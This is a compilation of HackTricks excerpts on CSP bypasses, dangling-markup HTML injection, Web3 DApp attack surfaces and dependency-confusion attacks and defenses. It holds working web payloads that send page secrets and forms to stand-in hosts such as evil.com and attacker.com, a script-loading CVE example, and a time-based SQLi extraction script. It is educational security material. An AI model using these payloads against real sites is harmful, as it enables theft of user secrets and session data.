- An `iframe` is created that points to a URL (let's call it `https://example.redirect.com`) which is permitted by CSP. - This URL then redirects to a secret URL (e.g., `https://usersecret.example2.com`) that is **not allowed** by CSP. - By listening to the `securitypolicyviolation` event, one can capture the `blockedURI` property. This property reveals the domain of the blocked URI, leaking the secret domain to which the initial URL redirected. It's interesting to note that browsers like Chrome and Firefox have different behaviors in handling iframes with respect to CSP, leading to potential leakage of sensitive information due to undefined behavior. Another technique involves exploiting the CSP itself to deduce the secret subdomain. This method relies on a binary search algorithm and adjusting the CSP to include specific domains that are deliberately blocked. For example, if the secret subdomain is composed of unknown characters, you can iteratively test different subdomains by modifying the CSP directive to block or allow these subdomains. Here’s a snippet showing how the CSP might be set up to facilitate this method: ```markdown img-src https://chall.secdriven.dev …
```

> Source: HackTricks

---

## Via Bookmarklets

This attack would imply some social engineering where the attacker **convinces the user to drag and drop a link over the bookmarklet of the browser**. This bookmarklet would contain **malicious javascript** code that when drag\&dropped or clicked would be executed in the context of the current web window, **bypassing CSP and allowing to steal sensitive information** such as cookies or tokens. For more information [**check the original report here**](https://socradar.io/csp-bypass-unveiled-the-hidden-threat-of-bookmarklets/).

> Source: HackTricks

---

## [CVE-2020-6519](https://www.perimeterx.com/tech-blog/2020/csp-bypass-vuln-disclosure/)

```javascript
document.querySelector("DIV").innerHTML = '<iframe src=\'javascript:var s = document.createElement("script");s.src = "https://pastebin.com/raw/dw5cWGK6";document.body.appendChild(s);\'></iframe>'
```

> Source: HackTricks

---

## img-src \*; via XSS (iframe) - Time attack

Notice the lack of the directive `'unsafe-inline'`\ This time you can make the victim **load** a page in **your control** via **XSS** with a `<iframe`. This time you are going to make the victim access the page from where you want to extract information (**CSRF**). You cannot access the content of the page, but if somehow you can **control the time the page needs to load** you can extract the information you need. This time a **flag** is going to be extracted, whenever a **char is correctly guessed** via SQLi the **response** takes **more time** due to the sleep function. Then, you will be able to extract the flag: ```html <iframe name="f" id="g"></iframe> // The bot will load an URL with the payload <script> let host = "http://x-oracle-v1.nn9ed.ka0labs.org" function gen(x) { x = escape(x.replace(/_/g, "\\_")) return `${host}/admin/search/x'union%20select(1)from%20challenge%20where%20flag%20like%20'${x}%25'and%201=sleep(0.1)%23` } function gen2(x) { x = escape(x) return `${host}/admin/search/x'union%20select(1)from%20challenge%20where%20flag='${x}'and%201=sleep(0.1)%23` } async function query(word, end = false) { let h = performance.now() f.location = end ? gen2(word) : gen(word) …
```

> Source: HackTricks

---

## missing **base-uri**

If the **base-uri** directive is missing you can abuse it to perform a [**dangling markup injection**](../dangling-markup-html-scriptless-injection/index.html). Moreover, if the **page is loading a script using a relative path** (like `<script src="/js/app.js">`) using a **Nonce**, you can abuse the **base** **tag** to make it **load** the script from **your own server achieving a XSS.**\ If the vulnerable page is loaded with **httpS**, make use an httpS url in the base.

```html
<base href="https://www.attacker.com/" />
```

> Source: HackTricks

---

## strict-dynamic

If you can somehow make an **allowed JS code created a new script tag** in the DOM with your JS code, because an allowed script is creating it, the **new script tag will be allowed to be executed**.

> Source: HackTricks

---

## Kill CSP via max_input_vars (headers already sent)

Because headers must be sent before any output, warnings emitted by PHP can invalidate later `header()` calls. If user input exceeds `max_input_vars`, PHP throws a startup warning first; any subsequent `header('Content-Security-Policy: ...')` will fail with “headers already sent”, effectively disabling CSP and allowing otherwise-blocked reflective XSS.

```php
<?php header("Content-Security-Policy: default-src 'none';"); echo $_GET['xss'];
```

Example:

```bash
# CSP in place → payload blocked by browser curl -i "http://orange.local/?xss=<svg/onload=alert(1)>" # Exceed max_input_vars to force warnings before header() → CSP stripped curl -i "http://orange.local/?xss=<svg/onload=alert(1)>&A=1&A=2&...&A=1000" # Warning: PHP Request Startup: Input variables exceeded 1000 ... # Warning: Cannot modify header information - headers already sent
```

> Source: HackTricks

---

## PHP Errors when too many params

According to the [**last technique commented in this video**](https://www.youtube.com/watch?v=Sm4G6cAHjWM), sending too many parameters (1001 GET parameters although you can also do it with POST params and more that 20 files). Any defined **`header()`** in the PHP web code **won't be sent** because of the error that this will trigger.

> Source: HackTricks

---

## PHP response buffer overload

PHP is known for **buffering the response to 4096** bytes by default. Therefore, if PHP is showing a warning, by providing **enough data inside warnings**, the **response** will be **sent** **before** the **CSP header**, causing the header to be ignored.\ Then, the technique consists basically in **filling the response buffer with warnings** so the CSP header isn't sent. Idea from [**this writeup**](https://hackmd.io/@terjanq/justCTF2020-writeups#Baby-CSP-web-6-solves-406-points).

> Source: HackTricks

---

## Directives

- **script-src**: Allows specific sources for JavaScript, including URLs, inline scripts, and scripts triggered by event handlers or XSLT stylesheets. - **default-src**: Sets a default policy for fetching resources when specific fetch directives are absent. - **child-src**: Specifies allowed resources for web workers and embedded frame contents. - **connect-src**: Restricts URLs which can be loaded using interfaces like fetch, WebSocket, XMLHttpRequest. - **frame-src**: Restricts URLs for frames. - **frame-ancestors**: Specifies which sources can embed the current page, applicable to elements like `<frame>`, `<iframe>`, `<object>`, `<embed>`, and `<applet>`. - **img-src**: Defines allowed sources for images. - **font-src**: Specifies valid sources for fonts loaded using `@font-face`. - **manifest-src**: Defines allowed sources of application manifest files. - **media-src**: Defines allowed sources for loading media objects. - **object-src**: Defines allowed sources for `<object>`, `<embed>`, and `<applet>` elements. - **base-uri**: Specifies allowed URLs for loading using `<base>` elements. - **form-action**: Lists valid endpoints for form submissions. - **plugin-types**: …

> Source: HackTricks

---

## Headers

CSP can be enforced or monitored using these headers: - `Content-Security-Policy`: Enforces the CSP; the browser blocks any violations. - `Content-Security-Policy-Report-Only`: Used for monitoring; reports violations without blocking them. Ideal for testing in pre-production environments.

> Source: HackTricks

---

## Sources

- `*`: Allows all URLs except those with `data:`, `blob:`, `filesystem:` schemes. - `'self'`: Allows loading from the same domain. - `'data'`: Allows resources to be loaded via the data scheme (e.g., Base64 encoded images). - `'none'`: Blocks loading from any source. - `'unsafe-eval'`: Allows the use of `eval()` and similar methods, not recommended for security reasons. - `'unsafe-hashes'`: Enables specific inline event handlers. - `'unsafe-inline'`: Allows the use of inline resources like inline `<script>` or `<style>`, not recommended for security reasons. - `'nonce'`: A whitelist for specific inline scripts using a cryptographic nonce (number used once). - If you have JS limited execution it's possible to get a used nonce inside the page with `doc.defaultView.top.document.querySelector("[nonce]")` and then reuse it to load a malicious script (if strict-dynamic is used, any allowed source can load new sources so this isn't needed), like in: Load script reusing noncearget.ownerDocument; a=doc.defaultView.top.document.querySelector("[nonce]"); b=doc.createElement("script"); b.src="//example.com/evil.js"; b.nonce=a.nonce; doc.body.appendChild(b)' /> ``` - `'sha256-<hash>'`: …
```

> Source: HackTricks

---

## CSP Bypass via `'self'`, `'unsafe-inline'`, and Iframes

Consider this policy:

```
Content-Security-Policy: default-src 'self' 'unsafe-inline';
```

Because `script-src` is absent, `default-src` is its fallback. The policy allows same-origin scripts and inline scripts, but it does **not** allow string-to-code APIs such as `eval()` or string arguments to `setTimeout()` and `setInterval()` because `'unsafe-eval'` is absent. It also uses `default-src` as the fallback for several other resource types. This is already a weak CSP: `'unsafe-inline'` permits inline JavaScript. The iframe technique below matters when an attacker can execute inline code in the protected parent but needs a less restricted same-origin child document to load another script.

> Source: HackTricks

---

## Abuse of JSONP

If you find a JSONP interface you could be able to call an arbitrary function with arbitrary data:

```html
<script src='/editor/sharing.js'>: ← Legitimate script function set_sharing(public) { if (public) request.access_mode = AM_PUBLIC; else request.access_mode = AM_PRIVATE; ... } <script src='/search?q=a&call=set_sharing'>: ← Injected JSONP call set_sharing({ ... })
```

Or you can even try to execute some javascript:

```html
<script src="/search?q=a&call=alert(1)"></script>
```

> Source: HackTricks

---

## Form parameter injection

You can change the path of a form and insert new values so an unexpected action will be performed:

```html
<form action="/change_settings.php"> <input type="hidden" name="invite_user" value="fredmbogo" /> ← Injected lines <form action="/change_settings.php"> ← Existing form (ignored by the parser) ... <input type="text" name="invite_user" value="" /> ← Subverted field ... <input type="hidden" name="xsrf_token" value="12345" /> ... </form> </form>
```

> Source: HackTricks

---

## HTML Leaks

Not every HTML connectivity leak works as dangling markup, but the HTTPLeaks corpus contains additional elements and attributes worth testing.

> Source: HackTricks

---

## Misleading script workflow 1 - HTML namespace attack

Insert a new tag with and id inside the HTML that will overwrite the next one and with a value that will affect the flow of a script. In this example you are selecting with whom a information is going to be shared:

```html
<input type="hidden" id="share_with" value="fredmbogo" /> ← Injected markup ... Share this status update with: ← Legitimate optional element of a dialog <input id="share_with" value="" /> ... function submit_status_update() { ... request.share_with = document.getElementById('share_with').value; ... }
```

> Source: HackTricks

---

## Misleading script workflow 2 - Script namespace attack

Create variables inside javascript namespace by inserting HTML tags. Then, this variable will affect the flow of the application:

```html
<img id="is_public" /> ← Injected markup ... // Legitimate application code follows function retrieve_acls() { ... if (response.access_mode == AM_PUBLIC) ← The subsequent assignment fails in IE is_public = true; else is_public = false; } function submit_new_acls() { ... if (is_public) request.access_mode = AM_PUBLIC; ← Condition always evaluates to true ... }
```

> Source: HackTricks

---

## New \

You can find detailed **research** on exploitable vulnerabilities of the \<portal tag in [this archived article](https://web.archive.org/web/20260000000000id_/https://research.securitum.com/security-analysis-of-portal-element/).\ At the moment of this writing you need to enable the portal tag on Chrome in `chrome://flags/#enable-portals` or it won't work. ```html
```

> Source: HackTricks

---

## Stealing clear text secrets

If you inject `<img src='http://evil.com/log.cgi?`, the browser may append the HTML through the next matching quote to the requested URL. If that captured chunk contains a secret, it is sent to the attacker's server. Test both single- and double-quoted variants because the surrounding markup determines where capture ends. If the `img` tag is forbidden (due to CSP for example) you can also use `<meta http-equiv="refresh" content="4; URL='http://evil.com/log.cgi?`

```html
<img src='http://attacker.com/log.php?HTML= <meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text= <meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=
```

Note that **Chrome blocks HTTP URLs** with "<" or "\n" in it, so you could try other protocol schemes like "ftp". You can also abuse CSS `@import` (will send all the code until it find a ";")

```html
<style>@import//hackvertor.co.uk? <--- Injected steal me!;
```

You could also use **`<table`**:

```html
<table background='//your-collaborator-id.burpcollaborator.net?'
```

You could also insert a `<base` tag. All the information will be sent until the quote is closed but it requires some user interaction (the user must click in some link, …

> Source: HackTricks

---

## Stealing clear text secrets 2

Using the latest mentioned technique to steal forms (injecting a new form header) you can then inject a new input field: ```html <input type='hidden' name='review_body' value=" ``` and this input field will contain all the content between its double quote and the next double quote in the HTML. This attack mix the "_**Stealing clear text secrets**_" with "_**Stealing forms2**_". You can do the same thing injecting a form and an `<option>` tag. All the data until a closed `</option>` is found will be sent: ```html <form action=http://google.com><input type="submit">Click Me</input><select name=xss>
```

> Source: HackTricks

---

## Stealing clear text secrets via noscript

`<noscript></noscript>` Is a tag whose content will be interpreted if the browser doesn't support javascript (you can enable/disable Javascript in Chrome in [chrome://settings/content/javascript](chrome://settings/content/javascript)). A way to exfiltrate the content of the web page from the point of injection to the bottom to an attacker controlled site will be injecting this:

```html
<noscript><form action=http://evil.com><input type=submit style="position:absolute;left:0;top:0;width:100%;height:100%;" type=submit value=""><textarea name=contents></noscript>
```

> Source: HackTricks

---

## Stealing forms

```html
<base href="http://evil.com/" />
```

Then, the forms that send data to path (like `<form action='update_profile.php'>`) will send the data to the malicious domain.

> Source: HackTricks

---

## Stealing forms 2

Set a form header: `<form action='http://evil.com/log_steal'>` this will overwrite the next form header and all the data from the form will be sent to the attacker.

> Source: HackTricks

---

## Dangling markup html scriptless injection

You could use **`meta http-equiv`** to perform **several actions** like setting a Cookie: `<meta http-equiv="Set-Cookie" Content="SESSID=1">` or performing a redirect (in 5s in this case): `<meta name="language" content="5;http://attacker.svg" HTTP-EQUIV="refresh" />` This can be **avoided** with a **CSP** regarding **http-equiv** ( `Content-Security-Policy: default-src 'self';`, or `Content-Security-Policy: http-equiv 'self';`)

> Source: HackTricks

---

## SS-Leaks

This is a **mix** between **dangling markup and XS-Leaks**. From one side the vulnerability allows to **inject HTML** (but not JS) in a page of the **same origin** of the one we will be attacking. On the other side we won't **attack** directly the page where we can inject HTML, but **another page**.

> Source: HackTricks

---

## Dangling Markup - HTML scriptless injection — Summary

This technique can extract information from a user's page when **HTML injection** is possible but direct [**XSS**](../xss-cross-site-scripting/index.html) is not. It is useful when a **secret appears in clear text** later in the HTML or when injected markup can disrupt an existing script workflow. Several techniques commented here can be used to bypass some [**Content Security Policy**](../content-security-policy-csp-bypass/index.html) by exfiltrating information in unexpected ways (html tags, CSS, http-meta tags, forms, base...).

> Source: HackTricks

---

## XS-Search/XS-Leaks

XS-Search techniques **exfiltrate cross-origin information through side channels**. They differ from dangling markup, although some also abuse injected HTML tags—with or without JavaScript—such as [**CSS Injection**](../xs-search/index.html#css-injection) or [**Lazy Load Images**](../xs-search/index.html#image-lazy-loading).

> Source: HackTricks

---

## Same-Site Leaks (SS-Leaks)

Same-site leaks (SS-Leaks) adapt cross-site leak techniques to HTML injection on the target site. The linked research uses nested `<object>` fallbacks, lazy loading, and responsive images to convert differences such as HTTP `200` versus `404` responses into requests to an attacker-controlled endpoint, even when `SameSite=Lax` cookies and a restrictive Content Security Policy prevent simpler XS-Leak techniques.

> Source: HackTricks

---

## Web2 vulnerabilities

Web2 vulnerabilities still affect these kinds of applications although their impact might vary: - **Client side vulnerabilities** have an increased impact as in the Web3 DApps the client is usually the one **performing the operations on the blockchain** through a wallet. This means that attacks like XSS that manage to execute JS code on the client side or that tampers with the content of the page can have a bigger impact as they can **interact with the wallet** and convince the user to perform undesired operations on the blockchain. - Note that usually even in these kinds of applications the client can still review the operations before signing them with the wallet. However, if the attacker is able to tamper with the content of the page, it can convince the user to sign a transaction that will perform an undesired operation on the blockchain. - **Server side vulnerabilities** are still present in the DApps that rely on a backend server. The impact of these vulnerabilities will depend on the architecture of the DApp. However, they could still be very problematic as an attacker might find in the backend **keys of the company** to access the funds of smart contracts, or could perform …

> Source: HackTricks

---

## "API-Enabled" DApps

These DApps are built on top of a blockchain but also rely on centralized APIs usually to gather information. They are **mostly decentralized** because even if they rely on a centralized API, the core functionality of the DApp is still on the blockchain. The communication of the client with the blockchain is usually done through a **wallet**. A good example of this type of DApp is a **NFT minting application**. The server allows images to be uploaded but the minting is done by the client through a wallet.

> Source: HackTricks

---

## "API-less" DApps

These DApps are built on top of a blockchain and do not rely on any centralized APIs or backend. You could think that the blockchain is the actual backend of the application. They are **fully decentralized** and can be accessed directly through the blockchain. In order to interact with the blockchain the client will usually use a **wallet**. The wallet will sign the transactions and send them to the blockchain. The client might also use a **node** to read data from the blockchain.

> Source: HackTricks

---

## "Full-Scale" DApps

These DApps are built on top of a blockchain but also rely on centralized APIs and backend servers. They **could be partially decentralized** as the client might be able to perform operations on the blockchain using a wallet. However, usually the **backend will also be able to perform operations on the blockchain**. A good example for this type of DApp is a cross-chain bridge where an offchain component is needed to **communicate with both smart contracts in different blockchains** to perform the transfer of assets.

> Source: HackTricks

---

## Web3 attack surface

Moving checks on-chain changes the trust boundaries but does not inherently reduce the attack surface. The smart contracts, frontend, wallet/provider bridge, RPC and indexing infrastructure, relayers, and centralized APIs must all be assessed. It might be possible to group web3 DApps vulnerabilities in the following categories: - **Mishandled On-Chain Transactions**: incorrectly formatted or unrestricted transaction APIs, lack of response-waiting and block-confirmation logic, exposure of sensitive data, and improper handling of failed, reverted, or internally-typed transactions that allow malicious calldata injections. - **Smart-Contract-Driven Backend Attacks**: storing or syncing sensitive data between contracts and databases without validation, unchecked event emissions or contract addresses, and exploitable contract vulnerabilities that can poison backend logic. - **Flawed Crypto-Asset Operations**: misprocessing different token types (native vs. ERC-20), ignoring decimal precision, failed transfers or internal transactions, and accepting fake, deflationary, rebase, or slippage-prone tokens without validation, enabling payload injections via token metadata. - **Wallet / …

> Source: HackTricks

---

## Backend<-->Blockchain desync - Race condition

In the scenario **`Poor Transaction Time Handling Leads to Race Condition`**, it is explained that in a game it was possible for the user to send a withdrawal request to the backend which would send the user coins, but while the transaction was still being processed, the user was able to use those coins to purchase items in the game, getting them for free. Another example could be to use the same coins to purchase different items as the backend is immediately giving the item to the user without waiting for the transaction to be confirmed and therefore waiting for the user balance in the blockchain to be reduced.

> Source: HackTricks

---

## DoS: Poor transaction handling time

In the scenario **`Poor Transaction Time Handling Leads to DoS`**, it is explained that because the backend will keep the HTTP request open until a transaction is performed, a user can easily send several HTTP requests to the backend, which will consume all the resources of the backend and will lead to a DoS.

> Source: HackTricks

---

## Frontend, provider and wallet discovery abuse

Modern DApps often assume that the wallet/provider layer is just plumbing, but this is an attack surface by itself: - **Injected provider confusion**: historically many DApps trusted whatever appeared in `window.ethereum`. With multiple extensions installed, the "last injector wins" problem and wallet impersonation become realistic attack paths. - **EIP-6963 abuse cases**: EIP-6963 improves multi-wallet discovery, but the spec explicitly calls out **provider-object tampering**, **wallet imitation/manipulation**, and even **malicious SVG icons** as security concerns. During pentests, check whether the DApp pins a provider by stable wallet metadata and whether two announced providers can reuse or tamper with the same identifiers. - **WalletConnect / session phishing**: if the application or wallet does not validate the real origin against the claimed metadata, a phishing domain can still present a believable session request. This is especially relevant when the workflow is "connect wallet first, inspect later". - **Blind chain switching**: some flows request `wallet_switchEthereumChain` and immediately build a transaction assuming the switch succeeded. If the application keeps stale …

> Source: HackTricks

---

## Mishandling of Asset Classes

In the scenario **`Mishandling of Asset Classes`**, it is explained that the backend confused a scam NFT in an address with 1 MATIC, therefore allowing an attacker to send hundreds of scam NFTs to the address and get 1 MATIC from the platform for each of them.

> Source: HackTricks

---

## Off-chain state, finality and indexer desynchronization

DApps usually do not read raw chain state directly for every action. They rely on RPC providers, webhooks, indexers, caches, and message queues. This introduces new exploitation opportunities: - **Reorg-sensitive accounting**: if the backend credits a deposit, bridge transfer, or in-game balance on the first seen event instead of after enough confirmations/finality, the user may get spendable off-chain credit from a transaction that disappears after a reorg. - **RPC split-brain**: one component may simulate a call with one RPC endpoint while another component watches logs or broadcasts through a different provider. Inconsistent mempool visibility, lagging nodes, or chain-specific quirks can create race conditions or logic bypasses. - **Indexer poisoning**: custom indexers that trust every emitted event or decode logs without validating the emitting contract/address can import attacker-controlled data into databases, leaderboards, bridge pipelines, or reward systems. - **Unsafe replay of backend actions**: webhook-driven bots, settlement workers, or queue consumers often assume event processing is idempotent. If the same event can be replayed after retries or reorg rewinds, …

> Source: HackTricks

---

## Signature-based approvals and gasless abuse

In many DApps, the most dangerous action is no longer an on-chain `approve`, but an off-chain signature that a relayer or router later cashes in. - **`permit` / signature approvals**: ERC-2612 allows changing `allowance` with a signed message. That means a phishing page or a compromised frontend can ask the victim to sign an approval that is later submitted by any relayer. - **Relayer optionality**: the ERC-2612 spec explicitly notes that a relayer gets a free option to submit or withhold a signed permit until `deadline`, so backend workflows that assume "signature received == action already happened" are wrong. - **Typed-data UX gaps**: wallets may render the domain and field names but still fail to explain the actual effect of the signature, especially when nested calldata, routers, or multicalls are involved. - **Permit-drainer pattern**: instead of asking for a visible `approve`, drainers may request typed-data signatures that authorize a spender or relay path. ERC-2612 and Permit2 use different message formats and nonce models, so identify the exact verifier before testing replay, deadline, and spender binding. From a tester perspective, search the frontend and backend for …

> Source: HackTricks

---

## Smart contract address validation

In the scenario **`Bridge Backend Lacks Smart Contract Address Validation`** it is explained how the backend was not properly checking the address of the smart contract, so it was possible for an attacker to deploy a fake smart contract, put funds on it, send the transaction to the backend and the backend would think that the user sent funds to the real smart contract and would give the user the tokens.

> Source: HackTricks

---

## Sponsored transaction / AA backend abuse

More recent DApps may expose relayer, bundler, or paymaster APIs to sponsor user actions. These systems introduce a classic Web2 abuse surface around a Web3 execution engine: - If the backend signs or sponsors **arbitrary calldata** or **arbitrary `UserOperation` objects**, an attacker may convert the API into a gas-burning primitive or a privileged execution oracle. - If validation only checks "this looks like our frontend submitted it", XSS or a compromised dependency can turn the victim browser into a signer for attacker-chosen sponsored actions. - If the system trusts that a later execution revert will undo the economic impact, it may still be exploitable because gas is already spent or the sponsor balance was already charged. Keep this page generic, but note that account-abstraction-specific bugs are covered in more detail here:

> Source: HackTricks

---

## Wasting Funds: Forcing backend to perform transactions

In the scenario **`Wasted Crypto in Gas via Unrestricted API`**, the attacker can force the backend to call functions of a smart contract that will consume gas. The attacker, just sending an ETH account number and with no limits, will force backend to call the smart contract to register it, which will consume gas.

> Source: HackTricks

---

## What is a DApp?

A decentralized application (DApp) places some application state or execution in smart contracts or another peer-to-peer protocol. Many production DApps are hybrid systems with a normal web frontend, RPC provider, indexer, and centralized API around the on-chain component; “decentralized” therefore describes an architectural property, not a guarantee of security or the absence of servers.

> Source: HackTricks

---

## AWS Fix

This vulnerability was found in AWS CodeArtifact (read the details in this blog post). AWS added controls to mark dependencies/feeds as internal vs external so the client won’t fetch “internal” names from upstream public registries.

> Source: HackTricks

---

## Basic Information

Dependency Confusion (a.k.a. substitution attacks) happens when a package manager resolves a dependency name from an unintended, less-trusted registry/source (usually a public registry) instead of the intended private/internal one. This typically leads to the installation of an attacker-controlled package. Common root causes: - Typosquatting/misspelling: Importing `reqests` instead of `requests` (resolves from public registry). - Non-existent/abandoned internal package: Importing `company-logging` that no longer exists internally, so the resolver looks in public registries and finds an attacker’s package. - Version preference across multiple registries: Importing an internal `company-requests` while the resolver is allowed to also query public registries and prefers the “best”/newer version published publicly by an attacker. Key idea: If the resolver can see multiple registries for the same package name and is allowed to pick the “best” candidate globally, you’re vulnerable unless you constrain resolution.

> Source: HackTricks

---

## CI/CD and Registry Controls That Help

- Private registry as a single ingress: - Use Artifactory/Nexus/CodeArtifact/GitHub Packages/Azure Artifacts as the only endpoint developers/CI can reach. - Implement block/allow rules so internal namespaces never resolve from upstream public sources. - Lockfiles are immutable in CI: - npm: commit `package-lock.json`, use `npm ci`. - Yarn: commit `yarn.lock`, use `yarn install --immutable`. - Python: commit hashed `requirements.txt`, enforce `--require-hashes`. - Gradle: commit `verification-metadata.xml` and fail on unknown artifacts. - Outbound egress control: block direct access from CI to public registries except via the approved proxy. - Name reservation: pre-register your internal names/namespaces in public registries where supported. - Package provenance / attestations: when publishing public packages, enable provenance/attestations to make tampering more detectable downstream.

> Source: HackTricks

---

## Cooldown / age-gate controls for fresh releases

Fresh malicious versions are often detected and removed quickly. Delaying adoption of newly published versions can block a large class of opportunistic supply-chain compromises:

```yaml
# pnpm-workspace.yaml minimumReleaseAge: 10080 # 7 days in minutes
```

```yaml
# .yarnrc.yml npmMinimalAgeGate: "7d"
```

```toml
# bunfig.toml [install] minimumReleaseAge = 604800 # 7 days in seconds
```

```ini
# .npmrc min-release-age=7
```

These controls do **not** replace lockfiles or trusted publishing, but they reduce exposure to packages published minutes or hours earlier.

> Source: HackTricks

---

## Detecting unauthorized publishes in trusted-publisher pipelines

If a package normally uses npm trusted publishing with GitHub Actions or GitLab OIDC, a release pushed with a stolen classic token often looks different from legitimate releases. Useful heuristics: - The package version exists in the registry but lacks the expected trusted-publisher / provenance metadata. - There is no matching git tag or release commit for the published version. - The package tarball adds a dependency whose only purpose is a lifecycle hook. - The newly added dependency is never referenced by the main library source. - The lockfile or install logs show `preinstall` / `postinstall` execution shortly before network egress or secret access from a runner. This is not limited to dependency confusion: it also catches compromise of maintainer credentials or leaked automation tokens.

> Source: HackTricks

---

## Defender Playbook (what actually prevents confusion)

High-level strategies that work across ecosystems: - Use unique internal namespaces and bind them to a single registry. - Avoid mixing trust levels at resolution time. Prefer a single internal registry that proxies approved public packages instead of giving package managers both internal and public endpoints. - For managers that support it, map packages to specific sources (no global “best-version” across registries). - Pin and lock: - Use lockfiles that record the resolved registry URLs (npm/yarn/pnpm) or use hash/attestation pinning (pip `--require-hashes`, Gradle dependency verification). - Block public fallback for internal names at the registry/network layer. - Reserve your internal names in public registries when feasible to prevent future squat.

> Source: HackTricks

---

## Ecosystem Notes and Secure Config Snippets

Below are pragmatic, minimal configs to reduce or eliminate dependency confusion. Prefer enforcing these in CI and developer environments.

> Source: HackTricks

---

## .NET (NuGet)

Use Package Source Mapping to tie package ID patterns to explicit sources and prevent resolution from unexpected feeds. nuget.config

```
<?xml version="1.0" encoding="utf-8"?> <configuration> <packageSources> <clear /> <add key="nuget.org" value="https://api.nuget.org/v3/index.json" /> <add key="corp" value="https://nuget.corp.example/v3/index.json" /> </packageSources> <packageSourceMapping> <packageSource key="nuget.org"> <package pattern="*" /> </packageSource> <packageSource key="corp"> <package pattern="Company.*" /> <package pattern="Internal.Utilities" /> </packageSource> </packageSourceMapping> </configuration>
```

> Source: HackTricks

---

## Go Modules

Configure private modules so the public proxy and checksum DB aren’t used for them.

```
# Use corporate proxy first, then public proxy as fallback export GOPROXY=https://goproxy.corp.example,https://proxy.golang.org # Mark private paths to skip proxy and checksum db export GOPRIVATE=*.corp.example.com,github.com/your-org/* export GONOSUMDB=*.corp.example.com,github.com/your-org/*
```

> Source: HackTricks

---

## Java (Maven/Gradle)

Maven settings.xml (mirror all to internal; disallow ad-hoc repos in POMs via Enforcer):

```
<settings> <mirrors> <mirror> <id>internal-mirror</id> <mirrorOf>*</mirrorOf> <url>https://maven.corp.example/repository/group</url> </mirror> </mirrors> </settings>
```

Add Enforcer to ban repositories declared in POMs and force usage of your mirror:

```
<plugin> <groupId>org.apache.maven.plugins</groupId> <artifactId>maven-enforcer-plugin</artifactId> <version>3.6.1</version> <executions> <execution> <id>enforce-no-repositories</id> <goals><goal>enforce</goal></goals> <configuration> <rules> <requireNoRepositories /> </rules> </configuration> </execution> </executions> </plugin>
```

Gradle: Centralize and lock dependencies. - Enforce repositories in `settings.gradle(.kts)` only:

```
dependencyResolutionManagement { repositoriesMode = RepositoriesMode.FAIL_ON_PROJECT_REPOS repositories { maven { url = uri("https://maven.corp.example/repository/group") } } }
```

- Enable dependency verification (checksums/signatures) and commit `gradle/verification-metadata.xml`.

> Source: HackTricks

---

## JavaScript/TypeScript (npm, Yarn, pnpm)

- Use scoped packages for all internal code and pin the scope to your private registry. - Keep installs immutable in CI (npm lockfile, `yarn install --immutable`). .npmrc (project-level)

```
# Bind internal scope to private registry; do not allow public fallback for @company/* @company:registry=https://registry.corp.example/npm/ # Always authenticate to the private registry //registry.corp.example/npm/:_authToken=${NPM_TOKEN} strict-ssl=true
```

package.json (for internal package)

```
{ "name": "@company/api-client", "version": "1.2.3", "private": false, "publishConfig": { "registry": "https://registry.corp.example/npm/", "access": "restricted" } }
```

Yarn Berry (.yarnrc.yml)

```
npmScopes: company: npmRegistryServer: "https://registry.corp.example/npm/" npmAlwaysAuth: true # CI should fail if lockfile would change enableImmutableInstalls: true
```

Operational tips: - Only publish internal packages within the `@company` scope. - For third-party packages, allow public registry via your private proxy/mirror, not directly from clients. - Consider enabling npm package provenance for public packages you publish to increase traceability (doesn’t by itself prevent confusion). - For …

> Source: HackTricks

---

## Python (pip / Poetry)

Core rule: Don’t use `--extra-index-url` to mix trust levels. Either: - Expose a single internal index that proxies and caches approved PyPI packages, or - Use explicit index selection and hash pinning. pip.conf

```
[global] index-url = https://pypi.corp.example/simple # Disallow source distributions when possible only-binary = :all: # Lock with hashes generated via pip-tools require-hashes = true
```

Generate hashed requirements with pip-tools:

```
# From pyproject.toml or requirements.in pip-compile --generate-hashes -o requirements.txt pip install --require-hashes -r requirements.txt
```

If you must reach public PyPI, do it via your internal proxy and maintain an explicit allowlist there. Avoid `--extra-index-url` in CI.

> Source: HackTricks

---

## Ruby (Bundler)

Use source blocks and disable multisource Gemfiles so gems come only from the intended repository. Gemfile

```
source "https://gems.corp.example" source "https://rubygems.org" do gem "rails" gem "pg" end source "https://gems.corp.example" do gem "company-logging" end
```

Enforce at config level:

```
bundle config set disable_multisource true
```

> Source: HackTricks

---

## Rust (Cargo)

Replace crates.io with an approved internal mirror or vendor directory for builds; do not allow arbitrary public fallback. .cargo/config.toml

```
[source.crates-io] replace-with = "corp-mirror" [source.corp-mirror] registry = "https://crates-mirror.corp.example/index"
```

For publishing, be explicit with `--registry` and keep credentials scoped to the target registry.

> Source: HackTricks

---

## Dependency Confusion — Exploitation

> [!WARNING] > In all cases, the attacker only needs to publish a malicious package with the same name as the dependency your build resolves from a public registry. Installation-time hooks (e.g., npm scripts) or import-time code paths often give code execution.

> Source: HackTricks

---

## Misspelled & Inexistent

If your project references a library that isn’t available in the private registry, and your tooling falls back to a public registry, an attacker can seed a malicious package with that name in the public registry. Your runners/CI/dev machines will fetch and execute it.

> Source: HackTricks

---

## Related pattern: compromise of a legitimate package release

Dependency confusion is not the only way to get install-time execution. If an attacker compromises the maintainer account or publishing token of a legitimate package, they can publish a malicious version of the real package and obtain code execution on every machine that installs it. Common pattern in the npm ecosystem: - The attacker modifies only `package.json` and adds a new dependency. - The new dependency is **never imported** by the main library, so source review of the application code may look clean. - The dependency contains a `preinstall`/`install`/`postinstall` hook that runs automatically during `npm install`, `npm ci`, Yarn, pnpm, or CI builds. - The hook fetches or drops the real payload, often choosing per-OS implants for macOS, Windows, and Linux. This is a useful red-team and incident-response mental model because **importing the victim library is not required**. The execution path is installation-time, not runtime. Minimal malicious pattern: `package.json` of the compromised package: ```json { "name": "popular-lib", "version": "1.2.4", "dependencies": { "helper-lib": "^4.2.1" } } ``` `package.json` of the injected dependency: ```json { "name": "helper-lib", …
```

> Source: HackTricks

---

## Unspecified Version / “Best-version” selection across indexes

Developers frequently leave versions unpinned or allow wide ranges. When a resolver is configured with both internal and public indexes, it may select the newest version regardless of source. For internal names like `requests-company`, if the internal index has `1.0.1` but an attacker publishes `1.0.2` to the public registry and your resolver considers both, the public package may win.

> Source: HackTricks

---

## Finding Vulnerable Libraries

In the original post about dependency confusion the author looked for thousands of exposed manifests (e.g., `package.json`, `requirements.txt`, lockfiles) to infer internal package names and then published higher-versioned packages to public registries.

> Source: HackTricks

---

## Practical Attacker Playbook (for red teams in authorized tests)

